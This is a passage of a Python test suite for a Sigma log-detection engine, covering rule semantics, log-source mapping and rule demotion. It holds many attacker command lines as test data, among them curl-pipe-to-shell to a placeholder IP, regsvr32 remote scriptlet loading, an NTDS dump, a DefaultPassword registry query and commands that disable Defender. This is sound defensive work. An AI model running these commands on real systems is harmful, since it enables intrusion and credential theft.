"""The Sigma engine that runs the community rules over attached log data.

Semantics checked with small rules (one per language feature), the row-shape
profiles that decide which rules run, and -- where /opt/sigma-rules is installed
-- every SigmaHQ regression event against the rule it was written for.
"""
import glob
import json
import os
import sys
import unittest

for _p in (os.path.dirname(os.path.abspath(__file__)),
           os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
import yaml  # noqa: E402
from _engine import X, S, lib, sigma_eval  # noqa: E402


def rule(detection, logsource=None, level="high"):
    return S.compile_rule({"title": "t", "id": "x", "level": level, "logsource": logsource or {"category": "proxy"},
                           "detection": detection})


PROXY = {"url": "http://h/", "useragent": "q"}     # a rule runs only on the rows of its product: rule() is for a proxy's rows


def hit(r, row):
    return bool(S.evaluate({**row, **PROXY}, [r]))


class RuleIndex(unittest.TestCase):
    """The index over the texts of all rules skips a rule without a try: it may never skip one that matches."""

    def hits(self, detection, *rows):
        r = rule(detection)
        return [hit(r, row) for row in rows], r

    def test_a_rule_waits_under_the_text_it_cannot_match_without(self):
        does, r = self.hits({"a": {"Image|endswith": "\\\\whoami.exe"}, "f": {"User": "x"}, "condition": "a and not f"},
                                 {"Image": "C:\\W\\WHOAMI.exe"}, {"Image": "C:\\W\\cmd.exe"}, {"other": "1"})
        self.assertEqual([True, False, False], does)
        self.assertTrue(r["clause"])

    def test_what_is_not_certain_is_always_tried(self):
        for d in ({"a": {"Image": None}, "condition": "a"}, {"a": {"x": "1"}, "condition": "not a"},
                  {"a": {"x|re": "a.c"}, "condition": "a"}, {"a": {"x|gt": 5}, "condition": "a"},
                  {"a": {"x": "1"}, "b": {"y|exists": False}, "condition": "a or b"}):
            self.assertIsNone(rule(d)["clause"], d)

    def test_lists_numbers_wildcards_and_keywords(self):
        for d, row in (({"a": {"EventID": [1, 4688]}, "condition": "a"}, {"EventID": 4688}),
                       ({"a": {"x|contains|all": ["ab", "cde"]}, "condition": "a"}, {"x": "CDE AB"}),
                       ({"a": {"x": "a*long?end"}, "condition": "a"}, {"x": "A1longXend"}),
                       ({"a": {"x": "yes"}, "condition": "a"}, {"x": ["no", "YES"]}),
                       ({"a": {"x": True}, "condition": "a"}, {"x": True}),
                       ({"a": {"x|windash|contains": " -enc "}, "condition": "a"}, {"x": "p /enc q"}),
                       ({"a": {"x|base64offset|contains": "http"}, "condition": "a"}, {"x": "..aHR0c.."}),
                       ({"k": ["mimikatz", "two words"], "condition": "k"}, {"m": "has Two Words in it"}),
                       ({"s1": {"x": "1"}, "s2": {"y": "2"}, "condition": "1 of s*"}, {"y": "2"})):
            does, r = self.hits(d, row)
            self.assertEqual([True], does, d)
            self.assertTrue(r["clause"], d)

    def test_no_installed_rule_is_skipped_on_a_row_made_to_match_it(self):
        """The same rule "or" a search that never matches has no text to wait for: the engine tries it on each row."""
        made = 0
        files = sorted(f for d in S.RULE_DIRS for f in glob.glob(os.path.join(d, "**", "*.yml"), recursive=True))
        for path in files[::3]:
            with open(path, encoding="utf-8") as f:
                doc = lib._sigma_yaml(f.read())[0]
            det = doc.get("detection")
            try:
                r = rule(det)
                always = rule({**det, "never": {"never|re": "(?!)"}, "condition": f"({det['condition']}) or never"})
            except (S.Unsupported, TypeError):
                continue
            self.assertIsNone(always["clause"], path)
            row = {}
            for field, text, _whole, _wild in r["clause"] or ():
                row.setdefault(field or "_text", text)
            if row and hit(always, row):
                made += 1
                self.assertTrue(hit(r, row), path)
        self.assertGreater(made, 20)


class Language(unittest.TestCase):

    def test_values_and_wildcards(self):
        r = rule({"sel": {"Image": "*\\cmd.exe"}, "condition": "sel"})
        self.assertTrue(hit(r, {"Image": "C:\\Windows\\System32\\CMD.EXE"}), "case-insensitive by default")
        self.assertFalse(hit(r, {"Image": "C:\\cmd.exe.bak"}), "whole value, not a substring")
        r = rule({"sel": {"x": "a?c"}, "condition": "sel"})
        self.assertTrue(hit(r, {"x": "abc"}))
        r = rule({"sel": {"x": "lit\\*"}, "condition": "sel"})
        self.assertTrue(hit(r, {"x": "lit*"}))
        self.assertFalse(hit(r, {"x": "literal"}), "an escaped * is a literal *")

    def test_modifiers(self):
        self.assertTrue(hit(rule({"s": {"c|contains": "\\sysvol\\"}, "condition": "s"}),
                            {"c": "findstr cpassword \\\\DC\\sysvol\\x.xml"}),
                        "a value ending in a backslash: the added wildcard must stay a wildcard")
        self.assertTrue(hit(rule({"s": {"c|contains|all": ["a", "b"]}, "condition": "s"}), {"c": "xbxa"}))
        self.assertFalse(hit(rule({"s": {"c|contains|all": ["a", "b"]}, "condition": "s"}), {"c": "xa"}))
        self.assertTrue(hit(rule({"s": {"c|startswith": "pow"}, "condition": "s"}), {"c": "PowerShell"}))
        self.assertTrue(hit(rule({"s": {"c|re": "^a.c$"}, "condition": "s"}), {"c": "abc"}))
        self.assertFalse(hit(rule({"s": {"c|re": "^A"}, "condition": "s"}), {"c": "abc"}), "re is cased")
        self.assertTrue(hit(rule({"s": {"c|re|i": "^A"}, "condition": "s"}), {"c": "abc"}))
        self.assertTrue(hit(rule({"s": {"ip|cidr": "10.0.0.0/8"}, "condition": "s"}), {"ip": "10.2.3.4"}))
        self.assertFalse(hit(rule({"s": {"ip|cidr": "10.0.0.0/8"}, "condition": "s"}), {"ip": "11.2.3.4"}))
        self.assertTrue(hit(rule({"s": {"c|windash|contains": " -enc "}, "condition": "s"}),
                            {"c": "powershell /enc AAA"}))
        import base64
        blob = base64.b64encode(b"xxIEX (New-Object Net.WebClient)").decode()
        self.assertTrue(hit(rule({"s": {"c|base64offset|contains": "IEX"}, "condition": "s"}), {"c": blob}))
        self.assertTrue(hit(rule({"s": {"n|gt": 5}, "condition": "s"}), {"n": "7"}))
        self.assertTrue(hit(rule({"s": {"a|exists": True}, "condition": "s"}), {"a": "x"}))
        self.assertTrue(hit(rule({"s": {"a|exists": False}, "condition": "s"}), {"b": "x"}))
        self.assertTrue(hit(rule({"s": {"a|fieldref": "b"}, "condition": "s"}), {"a": "1", "b": "1"}))
        self.assertTrue(hit(rule({"s": {"a": None}, "condition": "s"}), {"b": "x"}), "null = the field is missing")

    def test_conditions(self):
        det = {"sel_a": {"x": "1"}, "sel_b": {"y": "2"}, "filter": {"z": "3"},
               "condition": "1 of sel_* and not filter"}
        r = rule(det)
        self.assertTrue(hit(r, {"y": "2"}))
        self.assertFalse(hit(r, {"y": "2", "z": "3"}))
        r = rule({**det, "condition": "all of sel_*"})
        self.assertFalse(hit(r, {"x": "1"}))
        self.assertTrue(hit(r, {"x": "1", "y": "2"}))
        r = rule({**det, "condition": "(sel_a or sel_b) and not (filter)"})
        self.assertTrue(hit(r, {"x": "1"}))
        r = rule({**det, "condition": "1 of them"})
        self.assertTrue(hit(r, {"z": "3"}))

    def test_lists_and_keywords(self):
        r = rule({"s": [{"a": "1"}, {"b": "2"}], "condition": "s"})
        self.assertTrue(hit(r, {"b": "2"}), "a list of maps is OR")
        r = rule({"kw": ["Failed password", "*reverse*shell*"], "condition": "kw"})
        self.assertTrue(hit(r, {"_text": "sshd: Failed password for root"}))
        self.assertTrue(hit(r, {"msg": "a reverse bash shell opened"}))

    def test_what_cannot_be_evaluated_exactly_is_skipped(self):
        for det in ({"s": {"a|expand": "%x%"}, "condition": "s"},
                    {"s": {"a": "1"}, "condition": "s | count() by b > 5"},
                    {"s": {"a|weirdmod": "1"}, "condition": "s"}):
            with self.assertRaises(S.Unsupported):
                rule(det)

    def test_field_lookup(self):
        ev = S.Event({"Event.EventData.Image": "x", "Threat Name": "EICAR", "NewProcessName": "C:\\a.exe"})
        self.assertEqual("x", ev.get("Image"))
        self.assertEqual("EICAR", ev.get("ThreatName"))
        self.assertEqual("C:\\a.exe", S.Event({"NewProcessName": "C:\\a.exe"}).get("Image"), "4688 spelling")
        self.assertEqual("Microsoft-Windows-Eventlog", S.Event({"Provider": "Microsoft-Windows-Eventlog"}).get("Provider_Name"),
                         "event XML's Provider is what 86 SigmaHQ rules call Provider_Name")


class WhichRulesRun(unittest.TestCase):

    def test_profiles(self):
        P = S.profiles
        self.assertIn(("windows", "process_creation", "sysmon"),
                      P({"EventID": 1, "Channel": "Microsoft-Windows-Sysmon/Operational", "Image": "a"}))
        self.assertIn(("windows", "process_creation", "security"), P({"EventID": 4688, "Channel": "Security"}))
        # The names as Windows writes them (SigmaHQ's own table): a wrong one leaves the rules of that log silent
        for log, service in (("Microsoft-Windows-AppLocker/MSI and Script", "applocker"), ("Microsoft-Windows-AppLocker/EXE and DLL", "applocker"), ("PowerShellCore/Operational", "powershell"),
                             ("Microsoft-Windows-Windows Firewall With Advanced Security/Firewall", "firewall-as"), ("Microsoft-Windows-DNS Client Events/Operational", "dns-client"),
                             ("Microsoft-Windows-Security-Mitigations/Kernel Mode", "security-mitigations"), ("Microsoft-Windows-NTLM/Operational", "ntlm")):
            self.assertIn(("windows", None, service), P({"EventID": 9, "Channel": log}), log)
        self.assertIn(("okta", None, "okta"), P({"eventType": "x", "actor.alternateId": "a@b.c"}))
        self.assertIn((None, "proxy", None), P({"url": "http://x.com/a", "useragent": "curl"}))
        self.assertNotIn((None, "proxy", None), P({"cs-uri-stem": "/a", "sc-status": "200", "cs-method": "GET",
                                                    "cs(User-Agent)": "x"}),
                         "a web server log is no proxy log")
        self.assertIn((None, "webserver", None), P({"cs-uri-stem": "/a", "sc-status": "200"}))
        self.assertIn(("windows", "process_creation", None),
                      P({"ProcessCommandLine": "cmd /c x", "FolderPath": "C:\\Windows\\cmd.exe"}),
                      "EDR process telemetry")
        self.assertEqual(set(), P({"foo": "bar"}))
        lin = P({"EventID": "1", "Channel": "Linux-Sysmon/Operational", "Provider": "Linux-Sysmon",
                 "Image": "/bin/dd", "CommandLine": "dd of=/dev/sda if=/dev/zero"})
        self.assertIn(("linux", "process_creation", "sysmon"), lin, "Sysmon for Linux is Linux")
        ocsf = {"metadata.product.name": "CloudTrail", "api.operation": "StopLogging",
                "api.service.name": "cloudtrail.amazonaws.com", "api.response.error": ""}
        self.assertIn(("aws", None, "cloudtrail"), P(ocsf), "CloudTrail as OCSF (Security Lake)")
        self.assertEqual("StopLogging", S.Event(ocsf).get("eventName"))
        self.assertEqual("cloudtrail.amazonaws.com", S.Event(ocsf).get("eventSource"))
        oq = {"name": "es_process_events", "columns.event_type": "exec", "columns.path": "/sbin/kextload",
              "columns.cmdline": "kextload /tmp/evil.kext"}
        self.assertIn(("macos", "process_creation", None), P(oq), "osquery EndpointSecurity")
        self.assertEqual("/sbin/kextload", S.Event(oq).get("Image"))
        self.assertEqual("kextload /tmp/evil.kext", S.Event(oq).get("CommandLine"))
        self.assertFalse([p for p in lin if p[0] == "windows"], lin)

    def test_a_proxy_rule_never_fires_on_another_products_fields(self):
        r = {**rule({"s": {"c-useragent": "curl*"}, "condition": "s"}), "product": None, "category": "proxy"}
        self.assertEqual([], S.evaluate({"eventType": "x", "actor.alternateId": "a@b.c", "c-useragent": "curl/8"},
                                        [r]))


class NoisyRulesAreContext(unittest.TestCase):
    def setUp(self):
        import tempfile, textwrap
        from unittest import mock
        d = tempfile.mkdtemp()
        with open(os.path.join(d, "r.yml"), "w") as f:
            f.write(textwrap.dedent("""\
                title: Noisy
                id: 11111111-2222-3333-4444-555555555555
                level: medium
                logsource: {category: proxy}
                detection: {sel: {c-uri: '*x*'}, condition: sel}
            """))
        dl = os.path.join(d, "demote.yaml")
        with open(dl, "w") as f:
            f.write('11111111-2222-3333-4444-555555555555: "noisy"\n')
        for name, value in (("DEMOTE", dl), ("RULE_DIRS", (d,))):
            p = mock.patch.object(sigma_eval, name, value)
            p.start()
            self.addCleanup(p.stop)

    def test_a_listed_rule_loads_low_and_out_of_bursts(self):
        r = S.load()["rules"][0]
        self.assertEqual(("low", False), (r["level"], r["burst"]))

    def test_a_template_that_nobody_filled_in_is_not_read(self):
        with open(sigma_eval.DEMOTE, "w") as f:
            f.write('11111111-2222-3333-4444-555555555555: {template: "the countries"}\n')
        self.assertEqual([], S.load()["rules"])

    def test_a_context_hit_is_not_counted_toward_a_burst(self):
        out = [{"n": {}, "raw": {"c-uri": "/x", "url": "http://h/x", "useragent": "q"}}]
        X.sigma_pass(out)
        self.assertEqual(["sigma (context): Noisy"], out[0]["n"]["detected_by"])



class OrdinaryForms(unittest.TestCase):
    """config/sigma_demote.yaml: a rule that is lower only for the ordinary form of its command. The rule itself is
    made here (it matches every row): what is examined is `when`, `unless` and `level` of the list."""
    # id: (ordinary, attack); a text is the command line, or the script block where the list asks for one
    CASES = {
        "2aa1440c": ("bash -c echo aGk= | base64 -d > /tmp/out.txt", "bash -c echo aGk= | base64 -d | sh"),
        "7e3c4651": ("cat /etc/ld.so.preload", "bash -c echo /tmp/x.so >> /etc/ld.so.preload"),
        "fdd1bfb5": ("Mozilla/5.0", "Mozilla/4.0 (compatible; Metasploit RSPEC)"),
        "cc36992a": ("wevtutil sl Security /ms:104857600", "wevtutil sl Security /e:false /ms:104857600"),
        "1dd05363": ("mofcomp.exe storagewmi.mof", "mofcomp.exe C:\\Users\\Public\\a.mof"),
        "ce72ef99": ("net stop w3svc /y", "net stop WinDefend /y"),
        "ba3f5c1b": (("logman.exe", "logman create api t -exe c:\\w\\notepad.exe -mods advapi32.dll"), ("powershell.exe", "powershell [Win32]::VirtualAlloc(0, 4096)")),
        "24c8392b": ('schtasks /create /tn upd /tr "C:\\Program Files\\Acme\\agent.exe" /sc once /st 23:59', 'schtasks /create /tn upd /tr "C:\\Windows\\System32\\cmd.exe /c a.bat" /sc once /st 23:59'),
        "17a1be64": ('sc create acme binPath= "C:\\Windows\\System32\\svchost.exe -k acme" start= demand', 'sc create acme binPath= "C:\\Users\\Public\\svchost.exe -k acme" start= demand'),
        "c947b146": ("vssadmin resize shadowstorage /For=C: /On=D: /MaxSize=UNBOUNDED", "vssadmin resize shadowstorage /for=c: /on=c: /maxsize=401MB"),
        "0a13e132": ("auditpol /restore /file:c:\\auditpolicy.csv", "auditpol /clear /y"),
        "05b2aa93": ("reg delete \"HKLM\\SYSTEM\\CurrentControlSet\\Services\\ntds\\parameters\" /v \"Search Time Threshold (msecs)\" /f",
                     "reg delete HKLM\\SYSTEM\\CurrentControlSet\\Services\\WinDefend\\Parameters /v x /f"),
        "a16980c2": (("dnscmd.exe", "dnscmd /recordadd test.example.com test MX 10 mail.example.com"), ("cmd.exe", "cmd/cwhoami")),
        "77caf516": (("aws", "AssumedRole"), ("aws", "IAMUser")),
        "a520b1fe": (("aws", "AssumedRole"), ("aws", "Root")),
        "44778a54": (("aws", "backup.amazonaws.com"), ("aws", "203.0.113.9")),
        "30bcce26": ("sh -c '/Library/Application Support/Agent/tmp/Set Banner' / mac1", "sh -c /tmp/.x/run.sh"),
        "87e3c4e8": ("powershell -NoProfile -executionPolicy bypass -file \"C:\\Program Files\\Agent\\Scripts\\inventory.ps1\"",
                     "powershell -executionPolicy bypass -file C:\\Users\\Public\\a.ps1"),
        "fd877b94": ("reg export \"HKLM\\SYSTEM\\CurrentControlSet\\Services\\LanmanServer\\Shares\" shares.reg", "reg save HKLM\\SYSTEM C:\\Windows\\Temp\\s"),
        "2d3cdeec": ("appcmd.exe list traces /site.name:Shop /text:*", "appcmd.exe list apppool /text:*"),
        "6c8fbee5": ("sc sdset bits D:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)(A;;CCLCSWLOCRRC;;;SU)", "sc sdset bits D:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)(A;;KA;;;WD)"),
        "add64136": ("fsutil usn createjournal m=1000 a=100 c:", "fsutil usn deletejournal /d c:"),
        "f91e51c9": (("openfiles.exe", "openfiles /query /fo table /nh"), ("svc.exe", "svc /create /tn x /tr c:\\x.exe")),
        "6225c53a": ("reg add HKLM\\System\\CurrentControlSet\\Control\\DeviceGuard /v EnableVirtualizationBasedSecurity /t REG_DWORD /d 1 /f",
                     "reg add HKLM\\System\\CurrentControlSet\\Control\\DeviceGuard /v EnableVirtualizationBasedSecurity /t REG_DWORD /d 0 /f"),
        "737e618a": (("schtasks.exe", "schtasks /create /tn calculator /tr c:\\Windows\\System32\\calc.exe /sc once"), ("calc.exe", "C:\\Users\\Public\\calc.exe")),
        "99b7460d": ("cscript FindSQLInstalls.vbs SERVER01_sql_install_details.txt", "cscript //e:vbscript C:\\ProgramData\\note.txt"),
        "7a74da6b": ("msdt.exe -ep WindowsHelp id SearchDiagnostic", "msdt.exe /id PCWDiagnostic /skip force /param IT_BrowseForFile=x"),
        "b7e2a8d4": ("reg export \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\GPExtensions\" g.reg",
                     "reg query \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\" /v DefaultPassword"),
        "ab37a6ec": ("regsvr32 /s msxml.dll", "regsvr32 /s /u /i:http://192.0.2.7/a.sct scrobj.dll"),
        "a2ea3ae7": ("pnputil /enum-interfaces", "pnputil /add-driver c:\\temp\\x.inf /install"),
        "ae8b3efc": ("setspn -S HTTP/web1.example.com web1", "setspn -T example -Q */*"),
        "2452e632": ("nslookup -type=soa example.com", "nslookup -type=txt aGVsbG8.example.com"),
        "85c312b7": ("sc config dsrolesvc start= demand", "sc config WinDefend start= disabled"),
        "2afafd61": ("ntdsutil \"authoritative restore\" \"restore subtree ou=Sales,dc=example,dc=com\" q q", "ntdsutil \"ac i ntds\" \"ifm\" \"create full c:\\temp\" q q"),
        "536e2947": ("reg add HKLM\\Software\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging /v EnableScriptBlockLogging /t REG_DWORD /d 1 /f",
                     "reg add HKLM\\Software\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging /v EnableScriptBlockLogging /t REG_DWORD /d 0 /f"),
        "adf876b3": ("Test-NetConnection -ComputerName dns.example.com -Port 443", "Test-NetConnection -ComputerName dc1 -Port 4444"),
        "5cc90652": ("nltest /dsgetdc:example.com", "nltest /domain_trusts /all_trusts"),
        "c9fbe8e9": ("bcdedit /deletevalue {current} numproc", "bcdedit /set {default} safeboot network"),
        "aa7a3fce": ("Export-Certificate -Cert $c -FilePath c:\\certs\\ca.cer", "Export-PfxCertificate -Cert $c -FilePath c:\\certs\\a.pfx -Password $p"),
        "1bc2e6c5": ('osascript -e display notification "Build done" with title "Shop"', 'osascript -e display dialog "Password" default answer "" with hidden answer'),
        "4809c683": ("system_profiler SPHardwareDataType", "sh -c system_profiler SPHardwareDataType | grep -i vmware"),
        "2d5e7a8b": ("ioreg -rd1 -c IOPlatformExpertDevice", "sh -c ioreg -l | grep -e VirtualBox -e VMware"),
        "c70834fa": ("sh -c git rev-parse HEAD", "sh -c git log; curl http://203.0.113.5/a | sh"),
        "f598ea0c": ("PC1$", "ann"),
        "2d10095e": ("Get-Recipient -Identity alice@example.com", "New-MailboxExportRequest -Mailbox alice -FilePath \\\\srv\\c$\\a.pst; Get-Recipient"),
    }

    def test_only_the_ordinary_form_is_lower(self):
        import tempfile
        with open(sigma_eval.DEMOTE, encoding="utf-8") as f:
            forms = {k: v for k, v in yaml.safe_load(f).items() if isinstance(v, dict) and "template" not in v}
        self.assertEqual(sorted(self.CASES), sorted(i[:8] for i in forms), "each form has its two commands here")
        with tempfile.TemporaryDirectory() as d:
            with open(os.path.join(d, "r.yml"), "w", encoding="utf-8") as f:
                yaml.safe_dump_all([{"title": i, "id": i, "level": "high", "logsource": {"product": "windows"},
                                     "detection": {"sel": {"Computer": "w1"}, "condition": "sel"}} for i in forms], f)
            rules = S.load((d,))["rules"]
        self.assertEqual(2 * len(forms), len(rules), "a search of the list that cannot be read leaves one rule")
        for i, form in forms.items():
            for text, level in zip(self.CASES[i[:8]], (form.get("level", "low"), "high")):
                image, text = text if isinstance(text, tuple) else (text.split()[0].removesuffix(".exe") + ".exe", text)
                row = {"Computer": "w1", "EventID": 1, "Channel": "Microsoft-Windows-Sysmon/Operational", "Image": "C:\\Windows\\System32\\" + image,
                       "CommandLine": text, "ScriptBlockText": text, "c-useragent": text, "userIdentity.type": text, "sourceIPAddress": text, "SubjectUserName": text, "CurrentDirectory": "C:\\Windows\\System32\\"}
                with self.subTest(i, command=text):
                    self.assertEqual([level], [r["level"] for r in S.evaluate(row, [r for r in rules if r["id"] == i])])


class SuricataHttp(unittest.TestCase):
    """Suricata writes HTTP as http.url / http.http_method / http.status: the web
    rules named none of them, so no SigmaHQ or Splunk web rule saw Suricata."""
    EVE = {"event_type": "http", "src_ip": "10.0.0.5", "dest_ip": "10.0.0.9",
           "http": {"hostname": "wiki", "url": "/template/aui/text-inline.vm", "http_method": "POST",
                    "http_user_agent": "python-requests/2.31", "status": 200}}

    def test_a_web_server_rule_matches_suricata_http(self):
        r = S.compile_rule({"title": "t", "id": "x", "level": "high", "logsource": {"category": "webserver"},
                            "detection": {"sel": {"cs-uri-query|contains": "/template/aui/text-inline.vm",
                                                  "cs-method": "POST", "sc-status": [200, 202]},
                                          "condition": "sel"}})
        self.assertTrue(S.evaluate(X._flat(self.EVE), [r], {}))


class WebUrlParts(unittest.TestCase):
    """nginx (uri_path, uri_query) and IIS (cs-uri-stem, cs-uri-query) split the URL;
    a rule on the whole URL never matched them."""
    def fires(self, row):
        r = S.compile_rule({"title": "t", "id": "x", "level": "high", "logsource": {"category": "web"},
                            "detection": {"sel": {"c-uri": "*.jsp?cmd=*", "cs-method": "GET"},
                                          "condition": "sel"}})
        return bool(S.evaluate(row, [r], {}))

    def test_nginx_path_and_query(self):
        self.assertTrue(self.fires({"uri_path": "/shell.jsp", "uri_query": "cmd=whoami", "http_method": "GET",
                                    "status": "500", "src_ip": "73.245.172.254"}))

    def test_iis_stem_and_query(self):
        self.assertTrue(self.fires({"cs-uri-stem": "/shell.jsp", "cs-uri-query": "cmd=id", "cs-method": "GET",
                                    "sc-status": "200", "c-ip": "10.0.0.1"}))

    def test_a_firewall_url_log_is_web_too(self):
        self.assertTrue(self.fires({"url": "gw.example.com/shell.jsp?cmd=id", "http_method": "get",
                                    "user_agent": "curl/8", "src": "1.2.3.4", "dst": "5.6.7.8",
                                    "dst_port": "443", "action": "allow"}))

    def test_a_url_with_its_category_is_a_proxy_log(self):
        row = {"datetime": "2023-11-06 16:49:47 GMT", "action": "Blocked", "url": "dummy-url.example.com",
               "urlcategory": "Other Information Technology", "urlclass": "Legal Liability", "serverip": "1.2.3.4",
               "ClientIP": "10.0.0.5", "requestmethod": "POST", "useragent": "Mozilla/5.0"}
        r = S.compile_rule({"title": "t", "id": "x", "level": "high", "logsource": {"category": "proxy"},
                            "detection": {"sel": {"urlclass": "Legal Liability"}, "condition": "sel"}})
        self.assertTrue(S.evaluate(row, [r], {}))

    def test_no_query_is_the_path_alone(self):
        self.assertFalse(self.fires({"cs-uri-stem": "/shell.jsp", "cs-uri-query": "-", "cs-method": "GET",
                                     "sc-status": "200", "c-ip": "10.0.0.1"}))


class KubernetesAudit(unittest.TestCase):
    def test_an_api_server_audit_event_runs_the_kubernetes_rules(self):
        ev = {"kind": "Event", "apiVersion": "audit.k8s.io/v1", "auditID": "a9157591", "verb": "create",
              "user": {"username": "kubernetes-admin"}, "sourceIPs": ["176.95.188.101"],
              "objectRef": {"resource": "pods", "namespace": "default", "name": "privileged-the-pod"},
              "requestObject": {"spec": {"containers": [{"securityContext": {"privileged": True}}]}}}
        r = S.compile_rule({"title": "t", "id": "x", "level": "high",
                            "logsource": {"product": "kubernetes", "service": "audit"},
                            "detection": {"sel": {"verb": "create", "objectRef.resource": "pods"},
                                          "condition": "sel"}})
        self.assertTrue(S.evaluate(X._flat(ev), [r], {}))


class CiscoSecureFirewall(unittest.TestCase):
    def test_an_estreamer_record_runs_the_secure_firewall_rules(self):
        ev = {"EventType": "IntrusionEvent", "DeviceUUID": "11bc8e94", "ConnectionID": 1882,
              "InitiatorIP": "23.48.99.12", "ResponderIP": "172.16.3.110", "SignatureID": 65118}
        r = S.compile_rule({"title": "t", "id": "x", "level": "high",
                            "logsource": {"product": "cisco", "service": "secure_firewall"},
                            "detection": {"sel": {"EventType": "IntrusionEvent", "SignatureID": "65118"},
                                          "condition": "sel"}})
        self.assertTrue(S.evaluate(ev, [r], {}))
        self.assertFalse(S.evaluate(dict(ev, SignatureID=1), [r], {}))


class SecurityRegistryAudit(unittest.TestCase):
    """Security 4657 (registry object auditing) names the key as \\REGISTRY\\MACHINE\\...
    plus a value name: the registry rules were written for Sysmon and never ran on it."""
    EV = {"Provider": "Microsoft-Windows-Security-Auditing", "EventID": "4657", "Channel": "Security",
          "ObjectName": "\\REGISTRY\\MACHINE\\SYSTEM\\ControlSet001\\Control\\Lsa",
          "ObjectValueName": "Security Packages", "NewValue": "mimilib",
          "ProcessName": "C:\\Windows\\System32\\reg.exe"}

    def test_a_registry_rule_reads_4657(self):
        r = S.compile_rule({"title": "t", "id": "x", "level": "high",
                            "logsource": {"category": "registry_event", "product": "windows"},
                            "detection": {"sel": {"TargetObject|endswith": "\\Control\\Lsa\\Security Packages",
                                                  "Details": "mimilib"},
                                          "img": {"Image": None}, "condition": "sel and not img"}})
        self.assertTrue(S.evaluate(self.EV, [r], {}))


class JsonInsideAField(unittest.TestCase):
    """Duo's administrator log keeps the policy change as JSON text in "description";
    a rule names its keys (require_lock), as Splunk's spath reads them."""
    ROW = {"ctime": "Wed Jul  9 11:01:58 2025", "action": "policy_update", "actionlabel": "Modified policy",
           "isotimestamp": "2025-07-09T11:01:58+00:00", "object": "test1", "username": "Test Test",
           "description": '{"require_lock": false, "admin_email": "test@test.com"}'}

    def test_a_key_inside_json_text_is_a_field(self):
        r = S.compile_rule({"title": "t", "id": "x", "level": "high",
                            "logsource": {"product": "cisco", "service": "duo"},
                            "detection": {"sel": {"action": "policy_update", "require_lock": "false"},
                                          "condition": "sel"}})
        self.assertTrue(S.evaluate(X.sigma_event(self.ROW), [r], {}))
        self.assertFalse(S.evaluate(X.sigma_event(dict(self.ROW, description='{"require_lock": true}')), [r], {}))


class TrimmedO365Export(unittest.TestCase):
    def test_operation_and_organisation_without_workload_is_m365(self):
        ev = {"ObjectId": "Federation", "Operation": "Add-FederatedDomain",
              "OrganizationName": "contoso.onmicrosoft.com", "UserId": "NT AUTHORITY\\SYSTEM (w3wp)"}
        r = S.compile_rule({"title": "t", "id": "x", "level": "medium",
                            "logsource": {"product": "m365", "service": "audit"},
                            "detection": {"sel": {"Operation": "Add-FederatedDomain"}, "condition": "sel"}})
        self.assertTrue(S.evaluate(ev, [r], {}))


class CiscoAsaSyslog(unittest.TestCase):
    """ASA lines are text; the ASA rules name message_id and command, which Splunk's
    add-on extracts. Three phrasings of an executed command (111008 / 111010 / 111009)."""
    def fires(self, line):
        r = S.compile_rule({"title": "t", "id": "x", "level": "medium",
                            "logsource": {"product": "cisco", "service": "asa"},
                            "detection": {"sel": {"message_id": ["111008", "111010", "111009"],
                                                  "command": ["*no logging*", "show eigrp*"]},
                                          "condition": "sel"}})
        return bool(S.evaluate(X.sigma_event({"line": 1, "text": line}), [r], {}))

    def test_the_command_in_each_phrasing(self):
        self.assertTrue(self.fires("Oct 30 11:04:25 1.2.3.4 :2025-10-30T11:04:10Z: %ASA-5-111008: User 'admin' "
                                   "executed the 'no logging host inside 10.0.0.9' command."))
        self.assertTrue(self.fires("%ASA-5-111010: User 'admin', running 'N/A' from IP 89.245.16.3, "
                                   "executed 'no logging trap'"))
        self.assertTrue(self.fires("ciscoasa : %ASA-7-111009: User 'enable_15' executed cmd: show eigrp interfaces"))
        self.assertFalse(self.fires("%ASA-5-111008: User 'admin' executed the 'logging enable' command."))
        self.assertFalse(self.fires("sshd[1]: executed the 'no logging' command"))     # not an ASA line


class MoreWindowsChannels(unittest.TestCase):
    def test_sigmahq_channel_services_are_mapped(self):
        # Rules for these channels (AppX, CAPI2, LSA, OpenSSH...) never ran: no channel mapped to them.
        for chan, svc in (("Microsoft-Windows-AppXDeploymentServer/Operational", "appxdeployment-server"),
                          ("OpenSSH/Operational", "openssh"), ("Microsoft-Windows-CAPI2/Operational", "capi2")):
            ev = {"EventID": "1", "Channel": chan, "Provider": "x"}
            self.assertIn(("windows", None, svc), S.profiles(ev), chan)


class WildcardAfterABackslash(unittest.TestCase):
    def test_an_escaped_backslash_then_a_wildcard(self):
        # "USBSTOR\\\\*" = a backslash, then any text: the star was read as escaped.
        r = rule({"sel": {"TargetObject": "HKLM\\\\System\\\\CurrentControlSet\\\\Enum\\\\USBSTOR\\\\*"},
                  "condition": "sel"})
        self.assertTrue(hit(r, {"TargetObject": "HKLM\\System\\CurrentControlSet\\Enum\\USBSTOR\\Disk&Ven_X\\FriendlyName"}))
        r = rule({"sel": {"CommandLine": "a\\*b"}, "condition": "sel"})
        self.assertTrue(hit(r, {"CommandLine": "a*b"}))
        self.assertFalse(hit(r, {"CommandLine": "axxb"}))


class EsxiSyslog(unittest.TestCase):
    """ESXi lines read as structure (key=value, or columns split on spaces) lost the
    message the ESXi rules match: all 23 Splunk ESXi detections were silent."""
    HOSTD = ("May  7 17:58:34 192.168.8.233 2025-05-07T17:58:32.450Z localhost Hostd[263168]: [Originator@6876 "
             "sub=Vimsvc.ha-eventmgr opID=esxui-6fd9 sid=5290e005 user=root] Event 105 : ESXi Shell for the "
             "host localhost.lan has been enabled")
    VOBD = ("May  7 17:58:30 192.168.8.233 2025-05-07T17:58:28.526Z localhost vobd[262381]:  [UserLevelCorrelator] "
            "621288555us: [vob.user.ssh.enabled] SSH access has been enabled")

    def fires(self, raw, text):
        r = S.compile_rule({"title": "t", "id": "x", "level": "medium", "logsource": {"product": "esxi"},
                            "detection": {"sel": {"text": text}, "condition": "sel"}})
